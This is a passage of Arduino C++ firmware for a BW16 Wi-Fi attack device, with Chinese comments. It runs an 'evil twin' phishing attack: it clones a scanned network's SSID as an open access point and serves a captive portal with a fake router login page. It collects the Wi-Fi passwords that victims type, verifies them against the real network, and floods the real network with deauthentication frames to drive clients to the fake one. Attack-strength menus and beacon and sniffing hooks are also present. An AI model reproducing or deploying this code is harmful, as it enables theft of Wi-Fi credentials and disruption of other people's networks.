    while (digitalRead(KEY_BACK_PIN()) == LOW) { delay(10); }
    return false;
  }

  // OLED 弹窗提示由外部调用

  // 对于AP认证、控制页面，不强制要求预先在设备端选择SSID

  // 预检查：确保没有残留的钓鱼进程
  checkAndCleanupPhishingProcesses();

  // 使用通用函数清理之前的服务
  cleanupBeforePhishingStart();

  Serial.println("启动钓鱼专用AP模式(开放式)...");
  char test_channel_str[4];
  // 使用可写缓冲避免某些SDK对const字符串的限制
  // 根据选择菜单中的第一个已选网络设置SSID（若SSID为空则使用其MAC）
  String chosenSsid;
  if (!SelectedVector.empty()) {
    int chosenIndex = SelectedVector[0];
    if (chosenIndex >= 0 && (size_t)chosenIndex < scan_results.size()) {
      chosenSsid = scan_results[chosenIndex].ssid;
      memcpy(phishingTargetBSSID, scan_results[chosenIndex].bssid, 6);
      phishingHasTarget = true;
      if (chosenSsid.length() == 0) {
        char mac[18];
        snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
                 scan_results[chosenIndex].bssid[0],
                 scan_results[chosenIndex].bssid[1],
                 scan_results[chosenIndex].bssid[2],
                 scan_results[chosenIndex].bssid[3],
                 scan_results[chosenIndex].bssid[4],
                 scan_results[chosenIndex].bssid[5]);
        chosenSsid = String(mac);
      }
      web_test_channel_dynamic = scan_results[chosenIndex].channel;
    }
  }
  if (chosenSsid.length() == 0) chosenSsid = String("BW16-AP");
  if (web_test_channel_dynamic <= 0) web_test_channel_dynamic = WEB_TEST_CHANNEL;
  // 设置动态SSID
  web_test_ssid_dynamic = chosenSsid;
  // 生成信道字符串
  snprintf(test_channel_str, sizeof(test_channel_str), "%d", web_test_channel_dynamic);
  char webtest_ssid_buf[64];
  strncpy(webtest_ssid_buf, web_test_ssid_dynamic.c_str(), sizeof(webtest_ssid_buf) - 1);
  webtest_ssid_buf[sizeof(webtest_ssid_buf) - 1] = '\0';
  // 采用与 BW16-deauther2 相同的重试方式启动开放式AP
  int status = WL_IDLE_STATUS;
  unsigned long startTs = millis();
  const unsigned long AP_START_TIMEOUT_MS = 15000;
  while (status != WL_CONNECTED && (millis() - startTs) < AP_START_TIMEOUT_MS) {
    // 优先尝试3参开放式AP
    status = WiFi.apbegin(webtest_ssid_buf, test_channel_str, (uint8_t)0);
    if (status != WL_CONNECTED) {
      // 回退到4参版本，传递NULL密码以显式创建开放AP
      status = WiFi.apbegin(webtest_ssid_buf, (char*)NULL, test_channel_str, (uint8_t)0);
    }
    if (status != WL_CONNECTED) {
      delay(1000);
    }
  }
  if (status == WL_CONNECTED) {
    Serial.println("AP模式启动成功");
    Serial.println("SSID: " + chosenSsid);
    Serial.println("密码: <无密码>");
    Serial.println("信道: " + String(web_test_channel_dynamic));
    IPAddress apIp = WiFi.localIP();
    Serial.print("IP地址: ");
    Serial.println(apIp);

    // 启动DNS和Web服务
    startPhishingServices(apIp);

    startWebUILED();

    Serial.println("钓鱼模式启动完成，等待客户端连接...");
    // 初始化钓鱼去认证诱发计时，并发送一次预突发
    unsigned long nowInit = millis();
    lastPhishingDeauthMs = nowInit;
    lastPhishingBroadcastMs = nowInit;
    if (phishingHasTarget) {
      int dummy = 0;
      // 预突发：大幅增强攻击强度
      if (g_enhancedDeauthMode) {
        // 增强版：15批 * 6帧 = 90帧
        sendDeauthBatchEnhanced(phishingTargetBSSID, 15, dummy);
      } else {
        // 兼容模式：10批 * 3帧 = 30帧
        sendDeauthBurstToBssidUs(phishingTargetBSSID, 10, dummy, 250);
      }
    }
    return true;
  } else {
    Serial.println("AP模式启动失败!");
    return false;
  }
}

// ============ 通用资源清理函数 ============

// 停止Web服务器
void stopWebServer() {
  if (web_server_active) {
    Serial.println("停止Web服务器...");
    web_server.stop();
    web_server_active = false;
  }
}

// 停止DNS服务器
void stopDNSServer() {
  if (dns_server_active) {
    Serial.println("停止DNS服务器...");
    dnsServer.stop();
    dns_server_active = false;
  }
}

// 断开WiFi连接
void disconnectWiFi() {
  Serial.println("断开WiFi连接...");
  WiFi.disconnect();
}

// 清理客户端连接
void cleanupClients(int maxClients = 10) {
  Serial.println("清理客户端连接...");
  for (int i = 0; i < maxClients; i++) {
    WiFiClient client = web_server.available();
    if (client) {
      client.stop();
      delay(10);
    } else {
      break;
    }
  }
}

// 清理钓鱼内存资源
void cleanupPhishingMemory() {
  Serial.println("清理内存资源...");
  web_test_submitted_texts.clear();
  web_test_submitted_texts.shrink_to_fit();
}

// 重置钓鱼状态变量
void resetPhishingState() {
  web_test_active = false;
  g_webTestLocked = true;
  webtest_ui_page = 0;
  webtest_password_scroll = 0;
  webtest_password_cursor = 0;
  webtest_border_always_on = false;
  webtest_flash_remaining_toggles = 0;
  webtest_border_flash_visible = true;
}

// 停止所有攻击进程
void stopAllAttacks() {
  if (deauthAttackRunning) {
    Serial.println("停止解除认证攻击...");
    deauthAttackRunning = false;
    attackstate = 0;
  }
  
  if (beaconAttackRunning) {
    Serial.println("停止信标攻击...");
    beaconAttackRunning = false;
    becaonstate = 0;
  }
  restoreApChannel();   // [v1.7] 菜单停止攻击后把信道拉回管理AP信道
}

// 重置WiFi模块
void resetWiFiModule() {
  Serial.println("重置WiFi模块...");
  wifi_off();
  delay(200);
  wifi_on(RTW_MODE_AP);
  delay(200);
}

// 启动钓鱼服务
void startPhishingServices(IPAddress apIp) {
  // 确保服务已停止
  stopDNSServer();
  stopWebServer();
  
  // 启动DNS服务
  dnsServer.setResolvedIP(apIp[0], apIp[1], apIp[2], apIp[3]);
  dnsServer.begin();
  dns_server_active = true;
  
  // 启动Web服务
  web_server.begin();
  web_server_active = true;
  web_test_active = true;
  
  Serial.println("钓鱼服务启动完成");
}

// 启动Web UI服务
void startWebUIServices(IPAddress apIp) {
  // 确保服务已停止
  stopDNSServer();
  stopWebServer();
  
  // 启动DNS服务
  dnsServer.setResolvedIP(apIp[0], apIp[1], apIp[2], apIp[3]);
  dnsServer.begin();
  dns_server_active = true;
  
  // 启动Web服务
  web_server.begin();
  web_server_active = true;
  web_ui_active = true;
  
  Serial.println("Web UI服务启动完成");
}

// 显示钓鱼状态信息
void showPhishingStatus(const String& line1, const String& line2, int delayMs = 2000) {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  u8g2_for_adafruit_gfx.setCursor(5, 15);
  u8g2_for_adafruit_gfx.print(line1);
  u8g2_for_adafruit_gfx.setCursor(5, 35);
  u8g2_for_adafruit_gfx.print(line2);
  display.display();
  delay(delayMs);
}

// 重启原有AP模式
void restartOriginalAP() {
  Serial.println("重新启动原有AP模式...");
  String channelStr = String(current_channel);
  if (WiFi.apbegin(g_apSsid, g_apPass, (char *)channelStr.c_str())) {  // [v1.9.3] 用配置的热点名(原 ssid/pass 空串会报 "Error: SSID can't be empty")
    Serial.println("原有AP模式启动成功");
  } else {
    Serial.println("原有AP模式启动失败");
  }
}

// 检查并清理残留的钓鱼进程
void checkAndCleanupPhishingProcesses() {
  if (web_test_active || web_server_active || dns_server_active) {
    Serial.println("检测到残留的钓鱼进程，强制清理...");
    forceCleanupWebTest();
    delay(500); // 等待清理完成
  }
}

// 钓鱼启动前清理
void cleanupBeforePhishingStart() {
  Serial.println("清理之前的服务...");
  stopWebServer();
  stopDNSServer();
  disconnectWiFi();
  cleanupClients();
  cleanupPhishingMemory();
  
  // 重置钓鱼相关状态变量
  webtest_ui_page = 0;
  webtest_password_scroll = 0;
  webtest_password_cursor = 0;
  webtest_border_always_on = false;
  webtest_flash_remaining_toggles = 0;
  webtest_border_flash_visible = true;
  
  delay(100);
  // 彻底复位到AP模式，防止SDK沿用上次配置导致强制门户失效
  resetWiFiModule();
}

// 停止钓鱼服务（整合所有停止逻辑）
void stopPhishingServices() {
  // 使用通用函数清理资源
  stopAllAttacks();
  stopWebServer();
  stopDNSServer();
  disconnectWiFi();
  cleanupClients();
  cleanupPhishingMemory();
  resetPhishingState();
  closeWebUILED();
  
  // 重置WiFi模块
  resetWiFiModule();
  
  // 恢复原有AP模式
  restartOriginalAP();
  
  // 显示完成信息
  showPhishingStatus("钓鱼功能停止", "相关资源已清理", 2000);
}

// 执行钓鱼功能健康检查
void performPhishingHealthCheck(unsigned long currentTime) {
  static unsigned long last_health_check = 0;
  if (currentTime - last_health_check >= 30000) { // 每30秒检查一次
    last_health_check = currentTime;
    
    // 检查Web服务器和DNS服务器状态
    if (web_test_active && (!web_server_active || !dns_server_active)) {
      Serial.println("检测到钓鱼服务异常，自动清理资源...");
      forceCleanupWebTest();
      return;
    }
    
    // 检查内存使用情况
    if (web_test_submitted_texts.size() > 500) {
      Serial.println("钓鱼文本数据过多，清理旧数据...");
      web_test_submitted_texts.erase(web_test_submitted_texts.begin(), web_test_submitted_texts.begin() + 200);
      web_test_submitted_texts.shrink_to_fit();
    }
  }
}

// 执行Web UI健康检查
void performWebUIHealthCheck(unsigned long currentTime) {
  static unsigned long last_health_check = 0;
  if (currentTime - last_health_check >= 30000) { // 每30秒检查一次
    last_health_check = currentTime;
    
    // 检查Web服务器和DNS服务器状态
    if (web_ui_active && (!web_server_active || !dns_server_active)) {
      Serial.println("检测到Web UI服务异常，自动清理资源...");
      forceCleanupWebUI();
      return;
    }
    
    // 检查Web UI状态一致性
    if (web_ui_active != web_server_active) {
      Serial.println("检测到Web UI状态不一致，自动清理资源...");
      forceCleanupWebUI();
      return;
    }
  }
}

// 检查紧急停止组合键
void checkEmergencyStop() {
  if (digitalRead(KEY_UP_PIN()) == LOW && digitalRead(KEY_DOWN_PIN()) == LOW && digitalRead(KEY_OK_PIN()) == LOW) {
    if (web_test_active) {
      Serial.println("检测到紧急停止组合键，强制清理钓鱼资源...");
      forceCleanupWebTest();
      // 显示紧急停止信息
      showPhishingStatus("紧急停止已执行", "所有资源已清理", 3000);
    } else if (web_ui_active) {
      Serial.println("检测到紧急停止组合键，强制清理Web UI资源...");
      forceCleanupWebUI();
      // 显示紧急停止信息
      showPhishingStatus("Web UI紧急停止", "所有资源已清理", 3000);
    }
    // 等待按键释放
    while (digitalRead(KEY_UP_PIN()) == LOW || digitalRead(KEY_DOWN_PIN()) == LOW || digitalRead(KEY_OK_PIN()) == LOW) {
      delay(10);
    }
  }
}

// ===== 长按“返回”键 1.2 秒：一键停止所有攻击/Web功能 =====
void stopEverythingEmergency() {
  Serial.println("=== 长按返回：一键停止所有功能 ===");
  stopAllAttacks();
  stopAttack();
#if ENABLE_BLE
  stopWebBle();
#endif
  bool hadWeb = false;
  if (web_test_active) { forceCleanupWebTest(); hadWeb = true; }
  if (web_ui_active)   { forceCleanupWebUI();  hadWeb = true; }
  showPhishingStatus("已一键停止", hadWeb ? "攻击与Web已全部停止" : "所有攻击已停止", 2000);
}

void checkLongPressStop() {
  static unsigned long pressStart = 0;
  static bool wasPressed = false;
  if (digitalRead(KEY_BACK_PIN()) == LOW) {
    if (!wasPressed) {
      wasPressed = true;
      pressStart = millis();
    } else if (millis() - pressStart >= 1200UL) {
      stopEverythingEmergency();
      wasPressed = false;
      while (digitalRead(KEY_BACK_PIN()) == LOW) { delay(10); }
    }
  } else {
    // [v1.9.1] WebUI 模式下"短按返回"= 停止全部并退出后台, 回到功能菜单
    // (修"开机自动进入192.168.1.1界面后按键无效": 短按出菜单, 长按1.2s急停, 双通道)
    if (wasPressed && web_ui_active && !g_kmActive &&
        (millis() - pressStart) < 1150UL) {
      Serial.println("[WebUI] 短按返回 — 停止全部任务并退出后台, 返回功能菜单");
      Serial.println("[KeyHint] 重进后台: 菜单选 启动[Web UI]; 串口输 keymap 可对号按键");
      webStopEverything();
      webBatchDeauthClear();
      forceCleanupWebUI();
      restoreApChannel();
      wasPressed = false;
      pressStart = 0;
      return;
    }
    wasPressed = false;
  }
}

// ===== 攻击强度设置页面 =====
void homeActionAttackSettings() {
  bool exitMenu = false;
  const int itemCount = 3;
  const char* names[itemCount] = {"标准模式(温和省电)", "增强模式(默认推荐)", "极限模式(全速激进)"};
  int sel = g_attackPowerLevel;
  unsigned long lastUp = 0, lastDown = 0, lastOk = 0, lastBack = 0;
  bool needsDraw = true;
  while (!exitMenu) {
    unsigned long now = millis();
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      if (now - lastBack > 150) { exitMenu = true; }
      lastBack = now;
      delay(10);
      continue;
    }
    if (digitalRead(KEY_UP_PIN()) == LOW) {
      if (now - lastUp > 150) { sel = (sel + itemCount - 1) % itemCount; needsDraw = true; }
      lastUp = now;
    }
    if (digitalRead(KEY_DOWN_PIN()) == LOW) {
      if (now - lastDown > 150) { sel = (sel + 1) % itemCount; needsDraw = true; }
      lastDown = now;
    }
    if (digitalRead(KEY_OK_PIN()) == LOW) {
      if (now - lastOk > 250) {
        g_attackPowerLevel = sel;
        perdeauth = attackPowerPerdeauth();
        needsDraw = true;
      }
      lastOk = now;
    }
    if (needsDraw) {
      display.clearDisplay();
      display.setTextSize(1);
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      const char* title = "攻击强度设置";
      int tw = u8g2_for_adafruit_gfx.getUTF8Width(title);
      u8g2_for_adafruit_gfx.setCursor((display.width() - tw) / 2, 10);
      u8g2_for_adafruit_gfx.print(title);
      display.drawFastHLine(0, 13, display.width(), SSD1306_WHITE);
      for (int i = 0; i < itemCount; i++) {
        int yPos = 18 + i * 13;
        if (i == sel) {
          display.drawRoundRect(0, yPos - 2, display.width(), 13, 2, SSD1306_WHITE);
        }
        u8g2_for_adafruit_gfx.setCursor(i == sel ? 4 : 6, yPos + 9);
        if (i == sel) u8g2_for_adafruit_gfx.print("> ");
        u8g2_for_adafruit_gfx.print(names[i]);
        if (i == g_attackPowerLevel) u8g2_for_adafruit_gfx.print("[生效]");
      }
      u8g2_for_adafruit_gfx.setCursor(2, 63);
      u8g2_for_adafruit_gfx.print("上下选择 确认=应用 返回=退出");
      display.display();
      needsDraw = false;
    }
    delay(10);
  }
  stabilizeButtonState();
}

// 稳定按键状态，为确认弹窗做准备
void stabilizeButtonState() {
  // 等待按键状态稳定
  delay(200);
  // 确保没有按键被按下
  while (digitalRead(KEY_BACK_PIN()) == LOW || digitalRead(KEY_OK_PIN()) == LOW || 
         digitalRead(KEY_UP_PIN()) == LOW || digitalRead(KEY_DOWN_PIN()) == LOW) {
    delay(10);
  }
  delay(100); // 额外稳定时间
}

// 强制清理所有钓鱼相关资源（紧急清理函数）
void forceCleanupWebTest() {
  Serial.println("=== 强制清理钓鱼资源 ===");
  
  // 使用通用函数清理资源
  stopWebServer();
  stopDNSServer();
  disconnectWiFi();
  cleanupClients(20);
  cleanupPhishingMemory();
  resetPhishingState();
  stopAllAttacks();
  closeWebUILED();
  
  Serial.println("强制清理完成");
}

// 强制清理所有Web UI相关资源（紧急清理函数）
void forceCleanupWebUI() {
  Serial.println("=== 强制清理Web UI资源 ===");
  
  // 使用通用函数清理资源
  stopWebServer();
  stopDNSServer();
  disconnectWiFi();
  cleanupClients(20);
  
  // 重置Web UI状态
  web_ui_active = false;
  g_webUILocked = false;
  
  // 关闭LED
  closeWebUILED();
  
  Serial.println("Web UI强制清理完成");
}
// ============ Web UI 功能 ============

// 启动Web UI
void startWebUI() {
  Serial.println("=== 启动WebUI ===");
  Serial.println("关闭原有AP模式...");
  
  // 预检查：确保没有残留的Web UI进程
  if (web_ui_active || web_server_active || dns_server_active) {
    Serial.println("检测到残留的Web UI进程，强制清理...");
    forceCleanupWebUI();
    delay(500); // 等待清理完成
  }
  
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  
  // 显示启动信息
  u8g2_for_adafruit_gfx.setCursor(5, 15);
  u8g2_for_adafruit_gfx.print("正在启动Web UI...");
  display.display();
  
  // 使用通用函数清理之前的服务
  Serial.println("清理之前的服务...");
  stopWebServer();
  stopDNSServer();
  disconnectWiFi();
  cleanupClients();
  
  // 硬复位WiFi到AP模式，避免SDK沿用上次密码配置
  resetWiFiModule();
  
  // 启动WebUI专用AP模式
  Serial.println("启动WebUI专用AP模式...");
  char channel_str[4];
  sprintf(channel_str, "%d", WEB_UI_CHANNEL);
  if (WiFi.apbegin(WEB_UI_SSID, WEB_UI_PASSWORD, channel_str, 0)) {
    Serial.println("WebUI AP模式启动成功");
    Serial.println("SSID: " + String(WEB_UI_SSID));
    Serial.println("密码: " + String(WEB_UI_PASSWORD));
    Serial.println("信道: " + String(WEB_UI_CHANNEL));
    IPAddress apIp = WiFi.localIP();
    Serial.print("IP地址: ");
    Serial.println(apIp);
    
    // 启动Web UI服务
    startWebUIServices(apIp);
    
    // 设置WebUI锁定标志，防止再次启动AP模式
    g_webUILocked = true;
    
    // LED控制：绿灯常亮
    startWebUILED();
    
    // 显示运行状态（按需求格式，SSID/密码居中或滚动）
    display.clearDisplay();
    {
      const char* line1 = "192.168.1.1 [短按返回=菜单]";
      int w1 = u8g2_for_adafruit_gfx.getUTF8Width(line1);
      int x1 = (display.width() - w1) / 2; if (x1 < 0) x1 = 0;
      u8g2_for_adafruit_gfx.setCursor(x1, 10);
      u8g2_for_adafruit_gfx.print(line1);
    }
    // SSID 行
    {
      String ssidLine = String("SSID: ") + String(WEB_UI_SSID);
      int textW = u8g2_for_adafruit_gfx.getUTF8Width(ssidLine.c_str());
      const int y = 25;
      int x = 0;
      if (textW <= display.width() - 2) {
        x = (display.width() - textW) / 2; if (x < 0) x = 0;
        u8g2_for_adafruit_gfx.setCursor(x, y);
        u8g2_for_adafruit_gfx.print(ssidLine);
      } else {
        // 初次显示也采用滚动窗口方式，从0偏移开始
        int startX = 0;
        u8g2_for_adafruit_gfx.setCursor(2 - startX, y);
        u8g2_for_adafruit_gfx.print(ssidLine);
        u8g2_for_adafruit_gfx.setCursor(2 - startX + textW + 16, y);
        u8g2_for_adafruit_gfx.print(ssidLine);
      }
    }
    // 密码 行
    {
      String pwdLine = String("密码: ") + String(WEB_UI_PASSWORD);
      int textW = u8g2_for_adafruit_gfx.getUTF8Width(pwdLine.c_str());
      const int y = 40;
      int x = 0;
      if (textW <= display.width() - 2) {
        x = (display.width() - textW) / 2; if (x < 0) x = 0;
        u8g2_for_adafruit_gfx.setCursor(x, y);
        u8g2_for_adafruit_gfx.print(pwdLine);
      } else {
        int startX = 0;
        u8g2_for_adafruit_gfx.setCursor(2 - startX, y);
        u8g2_for_adafruit_gfx.print(pwdLine);
        u8g2_for_adafruit_gfx.setCursor(2 - startX + textW + 16, y);
        u8g2_for_adafruit_gfx.print(pwdLine);
      }
    }
    {
      const char* line4 = "按下BACK退出";
      int w4 = u8g2_for_adafruit_gfx.getUTF8Width(line4);
      int x4 = (display.width() - w4) / 2; if (x4 < 0) x4 = 0;
      u8g2_for_adafruit_gfx.setCursor(x4, 55);
      u8g2_for_adafruit_gfx.print(line4);
    }
    display.display();
    
    Serial.println("WebUI启动完成，等待客户端连接...");
    delay(3000);
  } else {
    Serial.println("WebUI AP模式启动失败!");
    display.clearDisplay();
    u8g2_for_adafruit_gfx.setCursor(5, 25);
    u8g2_for_adafruit_gfx.print("Web UI启动失败!");
    display.display();
    delay(2000);
  }
}

// 停止Web UI
// ---- [v1.9.3] 开机后台Web: 热点+网页服务直接在后台启动, 不切屏不抢屏, 屏幕照常进主菜单 ----
void startBgWeb() {
  if (web_ui_active || web_server_active || dns_server_active) {
    Serial.println("[BgWeb] 检测到残留Web进程, 强制清理...");
    forceCleanupWebUI();
    delay(300);
  }
  Serial.println("[BgWeb] 启动后台AP+Web服务...");
  stopWebServer();
  stopDNSServer();
  disconnectWiFi();
  cleanupClients();
  resetWiFiModule();
  char channel_str[4];
  sprintf(channel_str, "%d", WEB_UI_CHANNEL);
  if (!WiFi.apbegin(WEB_UI_SSID, WEB_UI_PASSWORD, channel_str, 0)) {
    WiFi.apbegin((char *)WEB_UI_SSID, (char *)WEB_UI_PASSWORD, channel_str, 0);
  }
  IPAddress apIp;
  unsigned long t0 = millis();
  do { apIp = WiFi.localIP(); delay(50); } while (apIp[0] == 0 && millis() - t0 < 3000);
  startWebUIServices(apIp);
  web_ui_active = false;      // 关键: 不进入WebUI屏幕模式, 留在主菜单
  g_bgWebActive = true;
  g_webUILocked = true;
  startWebUILED();
  Serial.print("[BgWeb] 后台已就绪: SSID=");
  Serial.print(WEB_UI_SSID);
  Serial.print("  IP=");
  Serial.print(apIp);
  Serial.println("  — 屏幕显示主菜单, 手机连热点即可开后台");
}

// ---- [v1.9.3] 菜单模式下的网页后台并行服务 ----
void webuiBackgroundTick() {
  if (g_webScanPending && g_scanDone && !g_webScanWentSta) {
    g_webScanPending = false;
  }
  if (g_webScanPending && g_webScanWentSta &&
      (g_scanDone || (millis() - g_webScanStartMs > 25000UL))) {
    wifi_off(); delay(200); wifi_on(RTW_MODE_AP); delay(300);
    {
      char channel_str[4];
      sprintf(channel_str, "%d", WEB_UI_CHANNEL);
      WiFi.apbegin(WEB_UI_SSID, WEB_UI_PASSWORD, channel_str, 0);
    }
    {
      IPAddress apIp; unsigned long t0 = millis();
      do { apIp = WiFi.localIP(); delay(50); } while (apIp[0] == 0 && millis() - t0 < 2000);
      startWebUIServices(apIp);
      web_ui_active = false;
      g_bgWebActive = true;
    }
    bool timedOut = !g_scanDone;
    g_webScanPending = false;
    g_webScanWentSta = false;
    Serial.println(timedOut ? "[BgWeb] 扫描超时(25s)，已恢复AP"
                            : "[BgWeb] 扫描完成，AP已恢复");
  }
  if (readyToSniff && !sniffer_active) {
    deauthAndSniff();
  }
  if (sniffer_active) {
    deauthAndSniff_update();
  }
  if (g_webDeauthActive) {
    executeWebDeauth();
  }
  if (beaconAttackRunning) {
    executeCustomBeaconFromWeb();
  }
#if ENABLE_BLE
  executeWebBle();
#endif
  for (int acc = 0; acc < 8; acc++) {
    WiFiClient client = web_server.available();
    if (!client) break;
    handleWebClient(client);
  }
}

void stopWebUI() {
  if (web_ui_active || g_bgWebActive) {   // [v1.9.3] 也响应后台Web模式
    g_bgWebActive = false;
    Serial.println("=== 关闭WebUI ===");
    
    // 使用通用函数停止服务
    stopWebServer();
    stopDNSServer();
    disconnectWiFi();
    cleanupClients();
    
    // 重置Web UI状态
    web_ui_active = false;
    g_webUILocked = false;
    
    // LED控制：绿灯关闭
    closeWebUILED();
    
    // 重置WiFi模块
    resetWiFiModule();
    
    // 重新启动原有AP模式
    restartOriginalAP();
    
    // 显示完成信息
    showPhishingStatus("Web UI已停止", "所有资源已清理", 2000);
    
    Serial.println("WebUI关闭完成，所有资源已清理");
  }
}

// 停止Web Test
void stopWebTest() {
  if (web_test_active) {
    Serial.println("=== 停止钓鱼 ===");
    
    // 使用通用函数停止钓鱼
    stopPhishingServices();
    
    Serial.println("钓鱼模式停止完成，所有资源已清理");
  }
}

// 处理Web Test客户端请求
void handleWebTestClient(WiFiClient& client) {
  String request = "";
  unsigned long timeout = millis() + 3000;
  while (client.connected() && millis() < timeout) {
    if (client.available()) {
      char c = client.read();
      request += c;
      if (request.endsWith("\r\n\r\n")) break;
    }
    delay(1);
  }

  String method = "GET";
  String path = "/";
  int firstSpace = request.indexOf(' ');
  int secondSpace = request.indexOf(' ', firstSpace + 1);
  if (firstSpace > 0 && secondSpace > firstSpace) {
    method = request.substring(0, firstSpace);
    path = request.substring(firstSpace + 1, secondSpace);
  }

  // 读取POST请求体（用于 /auth）
  String body = "";
  if (method == "POST") {
    int contentLengthPos = request.indexOf("Content-Length: ");
    if (contentLengthPos >= 0) {
      int contentLengthEnd = request.indexOf("\r\n", contentLengthPos);
      if (contentLengthEnd > contentLengthPos) {
        String contentLengthStr = request.substring(contentLengthPos + 16, contentLengthEnd);
        int contentLength = contentLengthStr.toInt();
        if (contentLength > 0) {
          unsigned long bodyTimeout = millis() + 2000;
          while (client.available() < contentLength && millis() < bodyTimeout) {
            delay(1);
          }
          for (int i = 0; i < contentLength && client.available(); i++) {
            body += (char)client.read();
          }
          request += body;
        }
      }
    }
  }

  // Captive Portal 常见探测端点：返回200并刷新到根，促使系统弹出门户
  if (path == "/generate_204" || path == "/gen_204" || path == "/ncsi.txt" || path == "/hotspot-detect.html" || path.startsWith("/connecttest.txt") || path.startsWith("/library/test/success.html") || path.startsWith("/success.txt")) {
    String body = "<html><head><meta http-equiv=\"refresh\" content=\"0; url=/\"></head><body></body></html>";
    String hdr = "HTTP/1.1 200 OK\r\n";
    hdr += "Content-Type: text/html\r\n";
    hdr += "Cache-Control: no-cache\r\n";
    hdr += "Content-Length: " + String(body.length()) + "\r\n";
    hdr += "Connection: close\r\n\r\n";
    client.print(hdr);
    client.print(body);
  }
  else if (path == "/" || path == "/index.html") {
    // 根据选择的AP页面类型返回对应HTML
    String header = "HTTP/1.1 200 OK\r\n";
    header += "Content-Type: text/html; charset=UTF-8\r\n";
    header += "Cache-Control: public, max-age=300\r\n";
    switch (g_apSelectedPage) {
      case AP_WEB_TEST:
        {
          size_t pageLen = strlen_P(WEB_AUTH1_HTML);
          header += "Content-Length: " + String(pageLen) + "\r\n";
          header += "Connection: close\r\n\r\n";
          client.print(header);
          client.print(F(WEB_AUTH1_HTML));
        }
        break;
      case AP_WEB_ROUTER_AUTH:
      default: {
        // 将模板中的 {SSID} 替换为目标WiFi的真实SSID，而不是固定的WEB_UI_SSID
        String page = FPSTR(WEB_AUTH2_HTML);
        String targetSsid = web_test_active ? web_test_ssid_dynamic : String(WEB_UI_SSID);
        page.replace("{SSID}", targetSsid);
        header += "Content-Length: " + String(page.length()) + "\r\n";
        header += "Connection: close\r\n\r\n";
        client.print(header);
        client.print(page);
        break;
      }
    }
  } else if (path == "/status") {
    handleStatusRequest(client);
  
  } else if (path == "/auth" && method == "POST") {
    // 解析极简JSON {"text":"..."}
    String text = "";
    int tPos = body.indexOf("\"text\":");
    if (tPos >= 0) {
      int firstQuote = body.indexOf('"', tPos + 6);
      if (firstQuote >= 0) {
        int secondQuote = body.indexOf('"', firstQuote + 1);
        if (secondQuote > firstQuote) {
          text = body.substring(firstQuote + 1, secondQuote);
        }
      }
    }
    // 存储提交的文本
    if (text.length() > 0) {
      web_test_submitted_texts.push_back(text);
      if (!webtest_border_always_on) {
        // 第一次收到密码：开启常亮
        webtest_border_always_on = true;
        webtest_flash_remaining_toggles = 0;
        webtest_border_flash_visible = true;
      } else {
        // 后续收到密码：触发两下闪烁（4次可见性翻转）
        webtest_flash_remaining_toggles = 4;
        webtest_last_flash_toggle_ms = millis();
        // 立即开始闪烁：从"熄灭"开始更明显
        webtest_border_flash_visible = false;
      }
      // 最多保留较多条目，避免占用内存过大
      if (web_test_submitted_texts.size() > 200) {
        web_test_submitted_texts.erase(web_test_submitted_texts.begin(), web_test_submitted_texts.begin() + 50);
        size_t vn = web_test_verify_status.size();
        if (vn > 0) {
          size_t eraseN = vn < 50 ? vn : 50;
          web_test_verify_status.erase(web_test_verify_status.begin(), web_test_verify_status.begin() + eraseN);
        }
      }
      // 自动验证排队(v1.3): 由主循环 portalVerifyTick() 逐条用STA接口连真实AP校验
      {
        int vidx = (int)web_test_submitted_texts.size() - 1;
        while ((int)web_test_verify_status.size() < (int)web_test_submitted_texts.size()) web_test_verify_status.push_back(0);
        if (!g_portalVerifyBusy) {
          g_portalVerifyBusy = true;
          g_portalVerifyIdx = vidx;
          g_portalVerifyPass = text;
          g_portalVerifySsid = web_test_active ? web_test_ssid_dynamic : String(WEB_UI_SSID);
        }
      }
    }

    String body = "{\"success\":true}";
    String hdr = "HTTP/1.1 200 OK\r\n";
    hdr += "Content-Type: application/json\r\n";
    hdr += "Cache-Control: no-cache\r\n";
    hdr += "Content-Length: " + String(body.length()) + "\r\n";
    hdr += "Connection: close\r\n\r\n";
    client.print(hdr);
    client.print(body);
  } else {
    String hdr = "HTTP/1.1 302 Found\r\n";
    hdr += "Location: /\r\n";
    hdr += "Cache-Control: no-cache\r\n";
    hdr += "Connection: close\r\n\r\n";
    client.print(hdr);
  }
  client.stop();
}

// 发送Web Test页面
void sendWebTestPage(WiFiClient& client) {
  String header = "HTTP/1.1 200 OK\r\n";
  header += "Content-Type: text/html; charset=UTF-8\r\n";
  header += "Connection: close\r\n\r\n";
  client.print(header);
  // 兼容旧调用：默认返回选择的页面
  switch (g_apSelectedPage) {
    case AP_WEB_TEST: client.print(F(WEB_AUTH1_HTML)); break;
    case AP_WEB_ROUTER_AUTH:
    default: {
      String page = FPSTR(WEB_AUTH2_HTML);
      String targetSsid = web_test_active ? web_test_ssid_dynamic : String(WEB_UI_SSID);
      page.replace("{SSID}", targetSsid);
      client.print(page);
      break;
    }
  }
}

// OLED：显示AP网页选择菜单（可扩展样式）
bool apWebPageSelectionMenu() {
  // 参考攻击/首页菜单，加入滚动与选择动画，适配128x64三行布局
  int sel = g_apSelectedPage;
  const int RECT_H = HOME_RECT_HEIGHT;
  if (sel < 0 || sel >= AP_MENU_ITEM_COUNT) sel = 0;

  // 添加去抖变量，与首页保持一致
  unsigned long lastUpTime = 0;
  unsigned long lastDownTime = 0;
  
  while (true) {
    unsigned long currentTime = millis();
    if (digitalRead(KEY_BACK_PIN()) == LOW) { return false; }
    if (digitalRead(KEY_OK_PIN()) == LOW) { g_apSelectedPage = sel; return true; }
    if (digitalRead(KEY_UP_PIN()) == LOW) { 
      if (currentTime - lastUpTime <= DEBOUNCE_DELAY) continue;
      if (sel > 0) sel--; 
      lastUpTime = currentTime;
    }
    if (digitalRead(KEY_DOWN_PIN()) == LOW) { 
      if (currentTime - lastDownTime <= DEBOUNCE_DELAY) continue;
      if (sel < AP_MENU_ITEM_COUNT - 1) sel++; 
      lastDownTime = currentTime;
    }

    // 静态绘制当前页与高亮
    display.clearDisplay();
    display.setTextSize(1);
    g_apBaseStartIndex = 0;
